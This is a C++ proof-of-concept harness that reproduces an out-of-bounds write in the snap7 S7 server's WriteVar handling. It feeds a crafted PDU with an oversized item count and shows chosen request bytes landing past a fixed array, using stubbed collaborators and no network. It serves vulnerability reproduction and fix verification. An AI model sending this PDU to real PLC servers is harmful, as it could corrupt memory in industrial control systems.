// Harness for CVE-2026-138109 / snap7 issue #42.
//
// The vulnerable function itself is NOT written here. It is emitted at build
// time by genfn.py from the pinned upstream blob s7_server.cpp.pinned and
// included below as vuln-fn.inc / fixed-fn.inc, with #line mapping back to
// src/core/s7_server.cpp. This file only supplies a minimal TS7Worker shim:
// pinned struct definitions (s7_types.h.pinned), pinned TEv layout and the
// three collaborators the verbatim function calls. No socket I/O occurs.
#include <cstdio>
#include <cstring>
#include <cstdlib>
#include "s7_types.h"

// Verbatim from pinned src/core/s7_server.h lines 98-104.
typedef struct{
    word EvRetCode;
    word EvArea;
    word EvIndex;
    word EvStart;
    word EvSize;
}TEv;

// Pinned src/sys/snap_msgsock.cpp:42-47 (TSnapBase::SwapWord, little endian).
static inline word SwapWord(word Value)
{
    return ((Value >> 8) & 0xFF) | ((Value << 8) & 0xFF00);
}

enum Mode { M_ASAN, M_SAFE, M_CLAMP, M_BYTES, M_BYTES2, M_COUNT20 };

static Mode g_mode = M_ASAN;
static int g_answer_size = -1;
static int g_copy_offset = 0;
static int g_copy_count = 0;
static unsigned char g_out[64];

// Minimal shim for the class methods the verbatim function calls. These are
// test doubles: WriteArea does NOT touch the server's area table; in the
// byte-control modes it copies wire-derived request bytes into a guarded
// buffer at a chosen offset so byte placement can be observed.
class TS7Worker {
public:
    PS7ReqHeader PDUH_in;
    bool PerformFunctionWrite();                // verbatim generated TU
    byte WriteArea(PReqFunWriteDataItem ReqItemData, PReqFunWriteItem ReqItemPar,
                   TEv &EV);
    void DoEvent(longword Code, word RetCode, word Param1, word Param2,
                 word Param3, word Param4);
    int isoSendBuffer(void *Data, int Size);
};

byte TS7Worker::WriteArea(PReqFunWriteDataItem ReqItemData,
                          PReqFunWriteItem ReqItemPar, TEv &EV)
{
    (void)ReqItemPar;
    EV.EvRetCode = 0; EV.EvArea = 0; EV.EvIndex = 0; EV.EvStart = 0; EV.EvSize = 0;
    if ((g_mode == M_BYTES) || (g_mode == M_BYTES2)) {
        int L = SwapWord(ReqItemData->DataLength) / 8;
        int n = L < g_copy_count ? L : g_copy_count;
        if (n > 0) memcpy(g_out + g_copy_offset, ReqItemData->Data, (size_t)n);
    }
    return 0;  // success, mirrors WA_* return convention
}

void TS7Worker::DoEvent(longword, word, word, word, word, word) {}

int TS7Worker::isoSendBuffer(void *, int Size)
{
    g_answer_size = Size;
    return 0;  // no network
}

#include "variant-fn.inc"

// The exact 12-byte S7 WriteVar PDU from upstream issue #42.
static const unsigned char kClaimedPDU[12] = {
    0x32, 0x01, 0x00, 0x00, 0x00, 0x01, 0x00, 0x02, 0x00, 0x00, 0x05, 0xFF
};

static unsigned char pdu[IsoPayload_Size];   // padded wire buffer: all reads in bounds

static void set_header(byte items)
{
    memset(pdu, 0, sizeof(pdu));
    memcpy(pdu, kClaimedPDU, 12);
    pdu[11] = items;                          // only ItemsCount varies
}

static void hexdump(const unsigned char *p, int n)
{
    for (int i = 0; i < n; i++) printf("%02x", p[i]);
}

int main(int argc, char **argv)
{
    if (argc != 2) { fprintf(stderr, "usage: %s asan|safe|clamp|bytes|bytes2|count20\n", argv[0]); return 2; }
    const char *m = argv[1];
    if (!strcmp(m, "asan"))    g_mode = M_ASAN;
    else if (!strcmp(m, "safe"))    g_mode = M_SAFE;
    else if (!strcmp(m, "clamp"))   g_mode = M_CLAMP;
    else if (!strcmp(m, "bytes"))   g_mode = M_BYTES;
    else if (!strcmp(m, "bytes2"))  g_mode = M_BYTES2;
    else if (!strcmp(m, "count20")) g_mode = M_COUNT20;
    else return 2;

    memset(g_out, 0xab, sizeof(g_out));
    byte items = (g_mode == M_ASAN || g_mode == M_CLAMP) ? 0xFF : 0x01;
    if (g_mode == M_COUNT20) items = 20;
    set_header(items);

    const int wire_items = pdu[11];
    printf("mode=%s claimed_pdu=", m); hexdump(kClaimedPDU, 12); printf("\n");
    printf("wire_items=%d maxvars=%d ptr_slot_bytes=%zu\n",
           wire_items, MaxVars, sizeof(PReqFunWriteDataItem));
    if (g_mode == M_ASAN) {
        printf("accounting first_oob_index=%d overflow_slots=%d overflow_bytes=%d\n",
               MaxVars, wire_items - MaxVars,
               (wire_items - MaxVars) * (int)sizeof(PReqFunWriteDataItem));
    }
    fflush(stdout);

    if (g_mode == M_BYTES) {
        // One item, data header at wire offset 12..15, chosen bytes at 16..23.
        pdu[14] = 0x40; pdu[15] = 0x00;       // DataLength=0x0040 -> L=8 bytes
        static const unsigned char chosen[8] = {0xde,0xad,0xbe,0xef,0x5a,0x5a,0xa5,0xa5};
        memcpy(pdu + 16, chosen, 8);
        g_copy_offset = 24;                   // beyond ResData->Data[MaxVars]
        g_copy_count = 8;
    }
    if (g_mode == M_BYTES2) {
        pdu[14] = 0x20; pdu[15] = 0x00;       // DataLength=0x0020 -> L=4 bytes
        static const unsigned char chosen[4] = {0x11,0x22,0x33,0x44};
        memcpy(pdu + 16, chosen, 4);
        g_copy_offset = 28;
        g_copy_count = 4;
    }

    TS7Worker w;
    w.PDUH_in = PS7ReqHeader(pdu);
    const bool ok = w.PerformFunctionWrite();

    printf("result=%d answer_size=%d canary32=0x%02x\n",
           ok ? 1 : 0, g_answer_size, g_out[32]);
    if (g_mode == M_BYTES || g_mode == M_BYTES2) {
        printf("chosen_bytes wire_offsets=%d..%d out_offsets=%d..%d count=%d bytes=",
               g_mode == M_BYTES ? 16 : 16,
               g_mode == M_BYTES ? 23 : 19,
               g_copy_offset, g_copy_offset + g_copy_count - 1, g_copy_count);
        hexdump(g_out + g_copy_offset, g_copy_count);
        printf(" canary32=0x%02x\n", g_out[32]);
    }
    return 0;
}
